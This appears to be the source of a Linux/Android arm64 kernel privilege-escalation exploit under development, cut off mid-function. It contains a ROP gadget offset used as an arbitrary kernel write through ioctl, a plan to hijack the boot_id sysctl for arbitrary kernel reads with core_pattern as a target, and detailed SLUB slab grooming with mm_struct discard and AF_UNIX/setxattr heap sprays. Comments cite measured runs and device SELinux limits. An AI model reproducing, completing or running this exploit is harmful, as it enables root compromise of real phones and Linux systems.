#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/un.h>
#include <pthread.h>
#include <sched.h>
#include <dirent.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <time.h>
#include <unistd.h>

#define main ksnitch_main
#include "ksnitch.c"
#undef main

#include "glstage.h"

/* offset of   str x1, [x2] ; ret   from _text, found by scanning .text of this
 * build.  unlocked_ioctl() is called with x1 = zero-extended cmd and x2 = arg,
 * so ioctl(fd, word, addr) becomes *(u64 *)addr = word. */
#define GADGET_STORE_OFF 0xdcecu

static struct gl_page g_gl_page;
static uint64_t g_gl_gadget;
static uint64_t g_gl_zero;
static uint64_t g_gl_ashmem_misc;
static uint64_t g_gl_core_pattern;
static uint64_t g_gl_random_table;

/* struct ctl_table random_table[5] is the boot_id entry in this build; its
 * .data field is what proc_do_uuid() dereferences, so writing a data pointer
 * there turns /proc/sys/kernel/random/boot_id into an arbitrary 16-byte read.
 * Measured from the build: random_table[5].data is at +5*0x40+0x08. */
#define GL_BOOTID_SLOT 0x148u

static void gl_dump_bootid(const char *tag)
{
    char b[128];
    int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    ssize_t n = -1;
    b[0] = 0;
    if (fd >= 0) {
        n = read(fd, b, sizeof(b) - 1);
        close(fd);
    }
    if (n > 0) {
        b[n] = 0;
        printf("[gl] boot_id(%s) = %s", tag, b);
    } else {
        printf("[gl] boot_id(%s) read failed errno=%d\n", tag, errno);
    }
    fflush(stdout);
}

#define PAGE_SIZE_BYTES 4096u
#define SLABINFO_BUFFER_BYTES (256u * 1024u)
#define MAX_HELD_PROCESSES 4096
#ifndef SPRAY_SOCKS
#define SPRAY_SOCKS 32
#endif
/* Upper bound on burst datagrams; one datagram pins one 4 KiB page. */
#ifndef SPRAY_BURST_MAX
#define SPRAY_BURST_MAX 512
#endif
#define SPRAY_PER_SOCKET 8
#ifndef SPRAY_BYTES
#define SPRAY_BYTES 3776
#endif
#define SKB_SHARED_BYTES 0x140
#ifndef GL_SEED_SLABS
#define SEED_SLABS 16
#else
/* Device path: the natural SLUB drain needs more than s->cpu_partial (13 for a
 * 896-byte object) slabs to go full -> empty in one release round, so the seed
 * wave has to be deeper than the fops-era groom. */
#define SEED_SLABS GL_SEED_SLABS
#endif
#define POST_FREE_HOLD_SECONDS 150
/* How many side-channel attempts to make inside one boot.  Each attempt costs
 * roughly 3-5 minutes under TCG (scan + teardown + rebuild + 252-base search),
 * so this is sized for the QEMU timeout, not for taste. */
#define KSNITCH_MAX_ATTEMPTS 5

/* Read the mm_struct cache's node-partial view from sysfs.
 *
 * /proc/kpageflags cannot report slab ownership here (KPF_SLAB is always 0 on
 * this kernel) and vmemmap is not reachable from the debugger either, so this
 * is the most direct in-guest signal available for "did the slab actually leave
 * the cache".
 *
 * Note sysfs reports only the node partial list (slabs/objects/partial), which
 * is exactly the subset that decides whether __slab_free will discard.
 */
static long slab_sysfs(const char *field)
{
    char path[128];
    snprintf(path, sizeof path, "/sys/kernel/slab/mm_struct/%s", field);
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    char buf[64] = {0};
    ssize_t n = read(fd, buf, sizeof buf - 1);
    close(fd);
    if (n <= 0)
        return -1;
    return strtol(buf, NULL, 10);
}

/* Report the mm_struct cache state using the authoritative sysfs fields.
 *
 * The /proc/slabinfo columns are easy to misread (its num_objs is a per-slab
 * figure, not a cache-wide one), and that mistake sent earlier analysis down
 * the wrong path.  /sys/kernel/slab/mm_struct exposes the real numbers:
 *
 *   total_objects   objects across the whole cache
 *   slabs           number of slabs in the cache
 *   partial         slabs currently on the node partial list
 *   objects_partial free objects on those partial slabs
 *   cpu_slabs       slabs held by per-CPU caches
 *   min_partial     5 here -- SLUB keeps up to this many empty slabs instead of
 *                   returning them to the page allocator
 */

/* Force every CPU to schedule something else.
 *
 * GDB (work/diag/gdbout.txt) read the leaked mm at the end of the free phase
 * and found mm_users=0 but mm_count=8 -- exactly one grab per vCPU.  Those are
 * active_mm references: a CPU that ran a kernel thread (kworker, ksoftirqd,
 * swapper) while this mm was the current one keeps a grab on it until it
 * switches away.  mm_struct is therefore NOT freed when the owning task exits,
 * which is why every slab counter stayed byte-identical across the whole
 * reclaim sequence (work/logs/r50-diag-r4.log).
 *
 * A task that sleeps on a CPU makes that CPU pick another task, and switching
 * away drops the borrowed reference.  So park one short-lived thread per CPU. */

/* The cpu the whole groom is pinned to.  The per-CPU partial chain is
 * per-cpu, so both the freeze and the drain must happen here. */
#ifndef GL_GROOM_CPU
#define GL_GROOM_CPU 2
#endif

/* Where the post-discard xattr spray keeps its files.  On the device mount(2)
 * is denied for the shell domain, so the device build overrides this with a
 * directory that already lives on /data. */
#ifndef GL_XATTR_DIR
#define GL_XATTR_DIR "/tmp/xattrspray"
#endif

/* Ballast children for the fixed-geometry groom (see the discard-condition
 * comment there).  540 = fifteen slabs, so freeing every second one leaves fifteen
 * partial pages against a min_partial of five. */
#ifndef GL_BURN
#define GL_BURN 720
#endif

#ifndef GL_BALLAST
#define GL_BALLAST 576
#endif
/* Fixed-geometry drain recipe, derived from put_cpu_partial()'s pobjects
 * arithmetic: phase A drains the chain (14 single-object pushes make
 * pobjects = 14 > cpu_partial, so unfreeze_partials() runs), the target then
 * freezes onto an empty chain (pobjects = 1), and 14 more pushes bring
 * pobjects past 13 again -- that drain is the one that carries the target onto
 * the node partial list, where emptying it discards it. */
/* The recipe validated in notes/CURRENT-STATE.md (g2-prefill-r1):
 *   prefill 13 pushes -> freeze the target (push #14) -> ONE more push, whose
 *   pre-insertion pobjects (14) exceeds cpu_partial (13) and therefore drains,
 *   carrying the target -- still at the head of the per-CPU chain -- onto the
 *   node partial list -> empty it immediately.
 * Any allocation in that window pops the chain head (___slab_alloc() 2828-2832)
 * and the drain never sees the target, which is what the larger push counts
 * tried in gl-unixprobeq-r7..r14 ran into. */
#ifndef GL_FIXED_PREFILL
#define GL_FIXED_PREFILL 13
#endif
#ifndef GL_FIXED_DRAIN_PUSHES
/* put_cpu_partial() compares oldpage->pobjects (the chain BEFORE the new page is
 * inserted) against cpu_partial, so N pushes reach pobjects == N but the drain
 * only fires while inserting push N+1.  16 leaves margin over the 15 needed. */
/* The drain only fires when the chain's accumulated free-object count exceeds
 * cpu_partial at an insertion.  A prefill free that lands in a page which was
 * already partial does NOT freeze it and contributes nothing, so relying on 13
 * prefills + 1 push leaves the count short about 40% of the time -- that is the
 * exact correlation measured across gl-unixprobeq-r24..r30: every run without a
 * discard had `slabs` unchanged, every hit had `slabs -1`.  Pushing 13 more
 * times after the freeze makes the threshold reachable even when half of the
 * prefills contribute nothing; whichever push crosses it drains the chain with
 * the target on it. */
#define GL_FIXED_DRAIN_PUSHES 13
#endif

#ifndef GL_MIN_SLOT
#define GL_MIN_SLOT 30
#endif

/* Keep every CPU busy with a *user* task while the leaker dies.
 *
 * Order matters.  mm_count only drops to zero if no CPU still has the dying mm
 * as its active_mm, and a CPU picks up that borrow when it runs a kernel thread
 * while the mm is current.  Churning only AFTER the kill (the earlier attempt,
 * work/diag/gdbout2.txt: mm_count 8 -> 1) leaves the exit window uncovered, so
 * one CPU can grab the reference and hold it indefinitely.
 *
 * Occupying all CPUs with our own user threads first means switching to them
 * makes each CPU drop whatever it borrowed, and during the exit the CPUs are
 * already running our mm instead of the leaker's. */
static volatile int g_occ_stop;
static int g_child_sweep;   /* set before fork: child should drop inherited fds */
static int g_offline_diag;

static void *cpu_occupier(void *arg)
{
    long cpu = (long)arg;
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu % CPU_SETSIZE, &set);
    sched_setaffinity(0, sizeof(set), &set);
    while (!__atomic_load_n(&g_occ_stop, __ATOMIC_ACQUIRE)) {
        sched_yield();
        usleep(500);
    }
    return NULL;
}

static int occ_start(pthread_t *tids, long ncpu)
{
    __atomic_store_n(&g_occ_stop, 0, __ATOMIC_RELEASE);
    int made = 0;
    for (long i = 0; i < ncpu; i++)
        if (pthread_create(&tids[made], NULL, cpu_occupier, (void *)i) == 0)
            made++;
    return made;
}

static void *active_mm_yielder(void *arg)
{
    long cpu = (long)arg;
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu % CPU_SETSIZE, &set);
    sched_setaffinity(0, sizeof(set), &set);
    for (int i = 0; i < 8; i++) {
        sched_yield();
        usleep(1000);
    }
    return NULL;
}

/* Churn one cpu at a time, groom cpu LAST.
 *
 * The object is only freed by the *last* mmdrop(), and free_mm() runs on the
 * cpu that executes it.  free_mm() -> kmem_cache_free() is also the first free
 * of a full slab, i.e. the freeze, and SLUB's frozen list is per-cpu.  So the
 * cpu that happens to run the last mmdrop decides which cpu's partial chain
 * the target slab lands on; a drain on any other cpu can never see it.
 *
 * Running the yielders one at a time and finishing with the groom cpu makes
 * that cpu's chain the one that receives the freeze. */
static void drop_active_mm(void)
{
    long ncpu = sysconf(_SC_NPROCESSORS_ONLN);
    if (ncpu < 1)
        ncpu = 1;
    if (ncpu > 64)
        ncpu = 64;
    for (int round = 0; round < 40; round++) {
        for (long i = 0; i <= ncpu; i++) {
            long cpu = (i == ncpu) ? GL_GROOM_CPU : i; /* groom cpu last */
            if (cpu >= ncpu)
                continue;
            pthread_t t;
            if (pthread_create(&t, NULL, active_mm_yielder, (void *)cpu) != 0)
                continue;
            pthread_join(t, NULL);
        }
        usleep(30000);
    }
}

/* Free order-3 blocks, summed over zones, from /proc/buddyinfo.
 *
 * Used only as a diagnostic: it shows whether the 32 KiB datagrams really turn
 * into order-3 page allocations (a 32448-byte datagram plus skb_shared_info is
 * exactly one 32 KiB block), and whether the discarded mm_struct slab changes
 * the count. */
static long buddy_order3(void)
{
    int fd = open("/proc/buddyinfo", O_RDONLY | O_CLOEXEC);
    char b[4096];
    ssize_t n;
    long total = 0;

    if (fd < 0)
        return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    b[n] = 0;
    for (char *line = strtok(b, "\n"); line; line = strtok(NULL, "\n")) {
        /* "Node 0, zone   DMA    1    1    1 ..." -- column index 3 is order-3 */
        char *p = strstr(line, "zone");
        int col = 0;
        if (!p)
            continue;
        for (char *tok = strtok(p, " "); tok; tok = strtok(NULL, " ")) {
            if (tok[0] < '0' || tok[0] > '9')
                continue;
            if (col == 3)
                total += strtol(tok, NULL, 10);
            col++;
        }
    }
    return total;
}

static void report_mm_cache(const char *tag)
{
    printf("[reclaim] %s: total_objects=%ld slabs=%ld partial=%ld "
           "objects_partial=%ld cpu_slabs=%ld\n",
           tag, slab_sysfs("total_objects"), slab_sysfs("slabs"),
           slab_sysfs("partial"), slab_sysfs("objects_partial"),
           slab_sysfs("cpu_slabs"));
    fflush(stdout);
}

#define KPF_SLAB_BIT 7

/* Sanity-check that an address really looks like a live mm_struct.
 *
 * kpageflags cannot answer this on this kernel: a full scan of the 2 GiB PFN
 * space reported zero pages with KPF_SLAB
 * (work/logs/ps-test.log: "total slab pages in RAM: 0"), so the PG_slab bit is
 * unusable here and every earlier "slab=no" reading was meaningless.
 *
 * Content is a better witness.  On this kernel struct mm_struct starts with
 * `struct vm_area_struct *mmap`, followed by mmap_cache/mmap_base/task_size and
 * then the pgd.  A live mm must have:
 *   - mmap either NULL (no vmas) or a kernel pointer
 *   - task_size == TASK_SIZE (a specific constant for 39-bit VA)
 *   - pgd pointing into a kernel address
 * A freed page instead contains buddy allocator list pointers and poison, so
 * these fields stop looking like a coherent mm.
 */
static void describe_mm(uint64_t mm)
{
    if (!mm) return;
    volatile uint64_t *p = (volatile uint64_t *)mm;
    printf("[reclaim] mm contents: mmap=%#llx mmap_cache=%#llx base=%#llx task_size=%#llx pgd=%#llx\n",
           (unsigned long long)p[0], (unsigned long long)p[1],
           (unsigned long long)p[2], (unsigned long long)p[3],
           (unsigned long long)p[4]);
    fflush(stdout);
}
static uint64_t page_struct_for(uint64_t page_va)
{
    /* vmemmap moves together with the linear map on this kernel, because
     * arch/arm64/include/asm/memory.h defines
     *     VMEMMAP_START = PAGE_OFFSET - VMEMMAP_SIZE
     * so relocating PAGE_OFFSET relocates vmemmap by the same amount.  The
     * kernel's "vmemmap :" banner prints the COMPILE-TIME value
     * (0xffffffbf00000000) and is therefore wrong after relocation.
     *
     * Recovering the base from the address is not possible either: the base is
     * only 1 GiB aligned, not 2 GiB (observed 0xffffffd4c0000000), so masking
     * down to a 2 GiB boundary lands on the wrong base and the resulting
     * struct page * points at unpopulated vmemmap.
     *
     * So read the base from the kernel's own boot banner via /proc/kmsg is not
     * available here; instead the probe simply reports candidate values and the
     * authoritative struct page * is computed by work/bin/run-verify.sh, which
     * has the boot log.  This function returns 0 to mean "not computed".
     */
    (void)page_va;
    return 0;
}

volatile uint64_t g_reclaim_mm;
volatile uint64_t g_reclaim_page_va;
/* Left 0: the GDB script derives struct page * from page_va using the
 * kernel's own vmemmap relation, which is more trustworthy than anything the
 * probe could compute without kernel headers. */
volatile uint64_t g_reclaim_page_struct;
volatile uint64_t g_reclaim_marker;
volatile int      g_reclaim_hold;

/* The device build uses a 32 KiB datagram so the skb data allocation is
 * order-3 instead of order-0; the assert only holds for the QEMU sizing. */
#ifndef GL_SPRAY_ORDER3
_Static_assert(SPRAY_BYTES + SKB_SHARED_BYTES == 4096,
               "AF_UNIX datagram must fill one dma-kmalloc-4k object");
#else
/* Device build: 32448 + 320 = 32768, i.e. one order-3 block, so the datagram's
 * skb data allocation competes for the discarded mm_struct slab. */
_Static_assert(SPRAY_BYTES + SKB_SHARED_BYTES == 32768,
               "order-3 datagram must fill one 32 KiB block");
#endif

struct cache_info {
    long active;
    long total;
    long object_size;
    long objects_per_slab;
    long pages_per_slab;
    long slabs;
};

struct proc_ref {
    pid_t pid;
    int mem_fd;
};

struct shared_result {
    volatile int go;
    volatile int state;
    volatile uint64_t mm;
};

static int slabinfo_fd = -1;
static char slabinfo_buffer[SLABINFO_BUFFER_BYTES];
static int spray_sockets[2][SPRAY_SOCKS][2];
static unsigned spray_index;
static unsigned burst_index;
struct shared_result *g_shared_result;
volatile int g_target_pid;

static uint64_t probe_now_ms(void)
{
    struct timespec time;
    clock_gettime(CLOCK_MONOTONIC, &time);
    return (uint64_t)time.tv_sec * 1000 + (uint64_t)time.tv_nsec / 1000000;
}

/* Read one SLUB sysfs counter for an arbitrary cache name.
 *
 * /proc/slabinfo is 0600 (root only), but the per-cache sysfs attributes are
 * 0644 and, in mm/slub.c, every one of them is a plain SLAB_ATTR_RO():
 * objs_per_slab (5379), partial (5465), cpu_slabs (5471), objects_partial
 * (5483), slabs (5566), total_objects (5572).  So the unprivileged path reads
 * the same numbers from /sys/kernel/slab/<cache>/<attr>. */
static long slab_sysfs_of(const char *cache, const char *attr)
{
    char path[192], buf[64];
    int fd;
    ssize_t n;

    snprintf(path, sizeof(path), "/sys/kernel/slab/%s/%s", cache, attr);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = '\0';
    return strtol(buf, NULL, 10);
}

static int cache_info_sysfs(const char *name, struct cache_info *result)
{
    struct cache_info found;

    memset(&found, 0, sizeof(found));
    found.objects_per_slab = slab_sysfs_of(name, "objs_per_slab");
    found.total = slab_sysfs_of(name, "total_objects");
    found.slabs = slab_sysfs_of(name, "slabs");
    found.active = slab_sysfs_of(name, "objects");
    found.object_size = slab_sysfs_of(name, "object_size");
    found.pages_per_slab = 0;
    if (found.objects_per_slab <= 0 || found.slabs < 0) {
        errno = ENOENT;
        return -1;
    }
    *result = found;
    return 0;
}

static int cache_info(const char *wanted_name, struct cache_info *result)
{
#ifdef GL_FIXED_GEOM
    /* Device geometry, read from NOTHING.
     *
     * On the device /proc/slabinfo is 0600 and every attribute under
     * /sys/kernel/slab/mm_struct/ is denied by SELinux, so the numbers are
     * fixed at build time.  They are not guesses:
     *   mm_struct is 864 bytes; HWCACHE_ALIGN rounds s->size to 896 -- the
     *   device's /sys/kernel/slab/mm_struct symlink literally reads
     *   ":A-0000896" -- so an order-3 (32 KiB) slab holds 32*1024/896 = 36
     *   objects, and mm/slub.c gives cpu_partial = 13 for sizes in
     *   [256, 1024) and min_partial = clamp(ilog2(896)/2) = 5.
     * The slab/object counts are reported as -1: unknown, not zero. */
    result->active = -1;
    result->total = -1;
    result->slabs = -1;
    result->pages_per_slab = 8;
    if (strcmp(wanted_name, "dma-kmalloc-4k") == 0) {
        /* order-3 slab holding eight 4096-byte objects; the harness also
         * sanity-checks these numbers, and the second spray (AF_UNIX datagrams)
         * depends on them. */
        result->object_size = 4096;
        result->objects_per_slab = 8;
    } else {
        result->object_size = GL_FIXED_OBJ_SIZE;
        result->objects_per_slab = GL_FIXED_OBJS;
    }
    return 0;
#endif
#ifdef GL_SYSFS_ONLY
    return cache_info_sysfs(wanted_name, result);
#endif
    if (slabinfo_fd < 0) {
        slabinfo_fd = open("/proc/slabinfo", O_RDONLY | O_CLOEXEC);
        if (slabinfo_fd < 0)
            return cache_info_sysfs(wanted_name, result);
    }
    if (lseek(slabinfo_fd, 0, SEEK_SET) < 0)
        return -1;

    size_t used = 0;
    while (used + 1 < sizeof(slabinfo_buffer)) {
        ssize_t count = read(slabinfo_fd, slabinfo_buffer + used,
                             sizeof(slabinfo_buffer) - used - 1);
        if (count < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (count == 0)
            break;
        used += (size_t)count;
    }
    if (used + 1 == sizeof(slabinfo_buffer)) {
        errno = EOVERFLOW;
        return -1;
    }
    slabinfo_buffer[used] = '\0';

    char *save = NULL;
    for (char *line = strtok_r(slabinfo_buffer, "\n", &save); line;
         line = strtok_r(NULL, "\n", &save)) {
        char name[64];
        struct cache_info found = {0};
        if (sscanf(line, "%63s %ld %ld %ld %ld %ld", name,
                   &found.active, &found.total, &found.object_size,
                   &found.objects_per_slab, &found.pages_per_slab) != 6 ||
            strcmp(name, wanted_name) != 0)
            continue;

        char *slabdata = strstr(line, ": slabdata ");
        if (!slabdata || sscanf(slabdata, ": slabdata %ld", &found.slabs) != 1) {
            errno = EPROTO;
            return -1;
        }
        *result = found;
        return 0;
    }

    return cache_info_sysfs(wanted_name, result);
}

/* Total "pages free" across zones, from /proc/zoneinfo.
 *
 * On the device /proc/slabinfo and /sys/kernel/slab/* are both denied, so the
 * only way to see whether the groom actually discarded a 32 KiB slab is the
 * buddy allocator's own accounting: a discarded slab returns 8 pages to its
 * zone, which shows up in /proc/zoneinfo (world-readable on the device).
 */
static long zone_free_pages(void)
{
	FILE *f = fopen("/proc/zoneinfo", "r");
	char line[256];
	long total = 0;
	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		char *p = strstr(line, "pages free");
		if (p) {
			long v = 0;
			if (sscanf(p + 10, "%ld", &v) == 1)
				total += v;
		}
	}
	fclose(f);
	return total;
}

static long cache_slabs(const char *name)
{
    struct cache_info info;
#ifdef GL_FIXED_GEOM
    (void)name;
    return -1;
#endif
    return cache_info(name, &info) == 0 ? info.slabs : -1;
}

static int open_mem(pid_t pid)
{
    char path[64];
    snprintf(path, sizeof(path), "/proc/%d/mem", pid);
    return open(path, O_RDONLY | O_CLOEXEC);
}


/* Drop every inherited fd in a freshly forked child.
 *
 * /proc/<pid>/mem holds an mm_count reference for the target mm
 * (fs/proc/base.c proc_mem_open() does mmgrab(mm)), released only when that fd
 * is closed.  fork() duplicates the fd table, so a child silently inherits the
 * parent's mem fds for OTHER processes -- and then those mm_structs can never
 * be freed while that child lives, no matter how carefully the parent closes
 * its own copies.
 *
 * That is the most plausible explanation for the observation that every SLUB
 * counter stayed byte-identical through the whole reclaim sequence: the groom
 * children and the leaker were never actually released.
 *
 * The child only needs stdin/stdout/stderr, so close everything else. */
static void child_close_inherited_fds(void)
{
    for (int fd = 3; fd < 1024; fd++)
        close(fd);
}

/* Which cpu a sleeping child should pin itself to.  The per-CPU partial chain
 * in SLUB is per cpu, and a slab is frozen onto the cpu that frees its first
 * object, so the later frees -- and the drain that discards the empty slab --
 * must run on the same cpu.  Children are forked unpinned for the leak phase
 * (pinning would cram KernelSnitch's 1024 pile threads onto one vCPU) and
 * pinned only for the release wave. */
static int g_pin_child_cpu = -1;

/* Drain-wave count; 0 disables the wave entirely (see the call site). */
#ifndef GL_DRAIN_WAVES
#define GL_DRAIN_WAVES 0
#endif

/* How many whole, slab-aligned slabs the drain wave fills.  cpu_partial is 13
 * for this cache and the drain fires on the 15th full->partial transition, so
 * anything >= 20 leaves margin. */
#ifndef GL_DRAIN_SLABS
#define GL_DRAIN_SLABS 24
#endif

/* The drain fires when the chain count *before* the new page is inserted
 * already exceeds cpu_partial (mm/slub.c:2476-2478, strict ">"), and the new
 * page is added afterwards.  So prefreezing GL_PREFILL full slabs leaves the
 * target's own freeze as push GL_PREFILL+1 and ONE more push drains the chain
 * with the target on it.  Keep that window at a single push: every extra push
 * is a chance for an allocation to pop the chain head (new_slab: in
 * ___slab_alloc), which silently takes the target off the chain.
 * Verified on the stand-alone probe: work/logs/g2-prefill-r1.log. */
#ifndef GL_PREFILL
#define GL_PREFILL 13
#endif
#ifndef GL_DRAIN_PUSHES
#define GL_DRAIN_PUSHES 2
#endif


static pid_t fork_sleeper(void)
{
    pid_t pid = fork();
    if (pid == 0) {
        if (g_pin_child_cpu >= 0) {
            cpu_set_t cs;
            CPU_ZERO(&cs);
            CPU_SET(g_pin_child_cpu, &cs);
            sched_setaffinity(0, sizeof(cs), &cs);
        }
        /* Only long-lived children need to drop inherited fds.
         *
         * Per the source check: inheriting a /proc/<pid>/mem descriptor adds a
         * *file* reference, not an mm_count reference (proc_mem_open() grabs
         * once at open; mem_release() drops once when the LAST file reference
         * goes).  So a child that dies during the experiment releases its
         * copies for free -- sweeping 3..1023 in every transient child was pure
         * cost, and it is what made the free phase take hours.
         *
         * A child that stays alive for the whole run is different: while it
         * holds a copy, mem_release() cannot run, so the target mm stays pinned.
         * Those few children must sweep. */
        if (g_child_sweep)
            child_close_inherited_fds();
        prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
        if (getppid() == 1)
            _exit(0);
        for (;;)
            pause();
    }
    return pid;
}

/* Allocate one mm_struct and KEEP IT ALLOCATED.
 *
 * The child must stay alive: its mm_struct is what occupies a slot in the
 * mm_struct slab, and reachable_mm_slots is spent nowhere else.  An earlier
 * revision killed the child right after opening /proc/<pid>/mem and relied on
 * that fd alone to pin the mm; measured on this kernel (work/logs/
 * mm-slab-count-r27.log) that does NOT keep the slot: mm_struct stayed at
 * "slabdata 1" across 4096 forks, so the boundary scan below could never
 * detect the slab rollover and grooming aborted every run.
 *
 * Measured growth once the child survives: 1 slab (36 objects) per 36 live
 * children -- 64 live children took mm_struct from 1 to 3 slabs.
 */
#ifdef GL_NO_SHRINK
/* Cycle SLUB's per-CPU partial chain without any privileged lever.
 *
 * Measured behaviour (work/logs/groom-r2.log): one bulk fork/kill takes
 * mm_struct from 24 slabs to 15 and then saturates, because new allocations
 * reuse the free objects sitting on the chain, so no NEW page is pushed and
 * put_cpu_partial() never reaches its drain.  A wave therefore has to be large
 * enough to consume the chain's free objects and force at least one fresh slab,
 * which is what makes pobjects exceed cpu_partial (13) and run
 * unfreeze_partials() -- the place where an empty slab is discard_slab()ed
 * without consulting min_partial.
 *
 * All children are pinned to the free-phase cpu and die there, so both the
 * freeze and the drain happen on the same cpu. */
static void drain_waves(int waves, int per_wave)
{
    pid_t *pids = calloc((size_t)per_wave, sizeof(pid_t));
    int n;
    if (!pids)
        return;
    g_pin_child_cpu = 2;
    for (int w = 0; w < waves; w++) {
        char tag[64];
        n = 0;
        for (int i = 0; i < per_wave; i++) {
            pid_t p = fork_sleeper();
            if (p > 0)
                pids[n++] = p;
        }
        usleep(200000);
        for (int i = 0; i < n; i++)
            kill(pids[i], SIGKILL);
        for (int i = 0; i < n; i++) {
            int st;
            waitpid(pids[i], &st, 0);
        }
        usleep(200000);
        snprintf(tag, sizeof(tag), "DIAG drain wave %d", w);
        report_mm_cache(tag);
    }
    free(pids);
}
#endif

static int start_sleeper_internal(struct proc_ref *process, int keep_live)
{
    process->pid = fork_sleeper();
    process->mem_fd = -1;
    if (process->pid <= 0)
        return -1;

    process->mem_fd = open_mem(process->pid);
    if (process->mem_fd >= 0) {
        if (!keep_live) {
            kill(process->pid, SIGKILL);
            waitpid(process->pid, NULL, 0);
            process->pid = -1;
        }
        return 0;
    }

    int saved_errno = errno;
    kill(process->pid, SIGKILL);
    waitpid(process->pid, NULL, 0);
    process->pid = -1;
    errno = saved_errno;
    return -1;
}

/* The default: child stays alive, holding one mm_struct slab slot. */
static int start_sleeper(struct proc_ref *process)
{
    return start_sleeper_internal(process, 1);
}

/* Fork a child that holds an mm_struct and keeps it alive, but do NOT open
 * /proc/<pid>/mem for it.
 *
 * The fd was only ever needed for the "close one at a time" release strategy:
 * proc_mem_open() does mmgrab(), so with the fd open the object survives the
 * task's exit and is freed by close() instead.  The drain path releases these
 * slabs by killing the task, and an open fd would then keep the object alive
 * so the free never happens at all -- which is exactly what r16/r17 showed
 * (four frees of pre/post objects, none of them froze a slab, while the wave
 * children, which have no fd, froze one page each). */
static int start_sleeper_nofd(struct proc_ref *process)
{
    process->pid = fork_sleeper();
    process->mem_fd = -1;
    if (process->pid <= 0)
        return -1;
    return 0;
}

static int start_live_sleeper(struct proc_ref *process)
{
    g_child_sweep = 1;
    int r = start_sleeper_internal(process, 1);
    g_child_sweep = 0;
    return r;
}

static void kill_processes(struct proc_ref *processes, size_t count)
{
    for (size_t i = 0; i < count; i++)
        if (processes[i].pid > 0)
            kill(processes[i].pid, SIGKILL);
    for (size_t i = 0; i < count; i++) {
        if (processes[i].pid > 0)
            waitpid(processes[i].pid, NULL, 0);
        processes[i].pid = -1;
    }
}

static void close_process_fds(struct proc_ref *processes, size_t count)
{
    for (size_t i = 0; i < count; i++) {
        if (processes[i].mem_fd >= 0)
            close(processes[i].mem_fd);
        processes[i].mem_fd = -1;
    }
}

static int setup_sockets(void)
{
    /* Larger socket buffers so more datagrams stay queued: after the target
     * block is discarded it can merge upward with a free buddy, and getting it
     * back then needs more order-3 requests than the 448 that fit with 1 MiB
     * (measured on gl-unixprobeq-r11: discard confirmed, spray still missed). */
    int buffer_size = 8 << 20;
    for (unsigned kind = 0; kind < 2; kind++) {
        for (unsigned i = 0; i < SPRAY_SOCKS; i++) {
            int *pair = spray_sockets[kind][i];
            if (socketpair(AF_UNIX, SOCK_DGRAM, 0, pair) < 0)
                return -1;
            setsockopt(pair[0], SOL_SOCKET, SO_SNDBUF,
                       &buffer_size, sizeof(buffer_size));
            setsockopt(pair[1], SOL_SOCKET, SO_RCVBUF,
                       &buffer_size, sizeof(buffer_size));
        }
    }
    return 0;
}

static int send_prefill(const unsigned char *payload)
{
    unsigned socket_index = (spray_index / SPRAY_PER_SOCKET) % SPRAY_SOCKS;
    spray_index++;
    int *pair = spray_sockets[0][socket_index];
    return send(pair[0], payload, SPRAY_BYTES, MSG_DONTWAIT) == SPRAY_BYTES ? 0 : -1;
}


/* ---- order-3 reclaim via setxattr -------------------------------------
 *
 * The target mm_struct slab is order-3 (32 KiB, 8 pages).  After DISCARD the
 * block sits on the buddy allocator's order-3 list, so only an order-3
 * allocation will take it back: AF_UNIX datagrams are order-0 and demonstrably
 * never touch it (see notes/ROUND28-RECLAIM-WORKING.md section 6).
 *
 * kmalloc-8k is the only order-3 cache reachable from user space here
 * (objsz=8192, obj/slab=4, pages/slab=8).  tmpfs implements setxattr for the
 * security.* namespace only (mm/shmem.c: shmem_xattr_handlers), and the process
 * runs as root, so security.* works while user.* returns EOPNOTSUPP.
 *
 * Each call allocates one 8 KiB object, i.e. a quarter of an order-3 slab.
 */
/* 8160, not 8192: the payload must share the kmalloc-8k object with the
 * struct simple_xattr header.
 *
 * fs/xattr.c: simple_xattr_alloc() does kmalloc(sizeof(*new_xattr) + size), and
 * sizeof(struct simple_xattr) is 32 on this build, so a 8192-byte value asks for
 * 8224 bytes -- past KMALLOC_MAX_CACHE_SIZE (8192) -- and the allocator falls
 * through to kmalloc_large(), i.e. straight to the page allocator, bypassing
 * order-3 slabs entirely.
 *
 * Measured: with 8192 the spray produced "kmalloc-8k slabs 24 -> 24 (delta 0)"
 * over 256 calls, so the payload never entered the cache the whole reclaim
 * depends on.  With 8160 the same 64 calls produce "24 -> 92 (delta 68)". */
/* Payload size for the post-discard spray.
 *
 * 8160 + header lands in kmalloc-8192, i.e. an order-1 request.  Buddy serves
 * order-1 from its own free list, and the three-minute live-child leak before
 * the groom leaves plenty of order-1 pages free, so the request no longer has
 * to split the order-3 block we just freed -- measured: three consecutive runs
 * in which the groom discarded the slab and the walk then hung on a fake lock
 * that was not ours.  Asking for ~32 KiB instead makes kmalloc_large() call
 * alloc_pages(order=3) directly, which can only be satisfied by a contiguous
 * 32 KiB block: the one we just freed is at the head of that list. */
#ifndef XATTR_PAYLOAD
#define XATTR_PAYLOAD 32700
#endif
#define XATTR_MAX_CALLS 256
#define XATTR_MOUNT GL_XATTR_DIR

static int g_xattr_made;
static int g_xattr_armed;
static unsigned char *g_xattr_payload;
static char g_xattr_path[XATTR_MAX_CALLS][32];

static int xattr_spray_prepare(void)
{
    mkdir(XATTR_MOUNT, 0700);
    if (mount("tmpfs", XATTR_MOUNT, "tmpfs", 0, "size=64m") < 0 &&
        errno != EBUSY) {
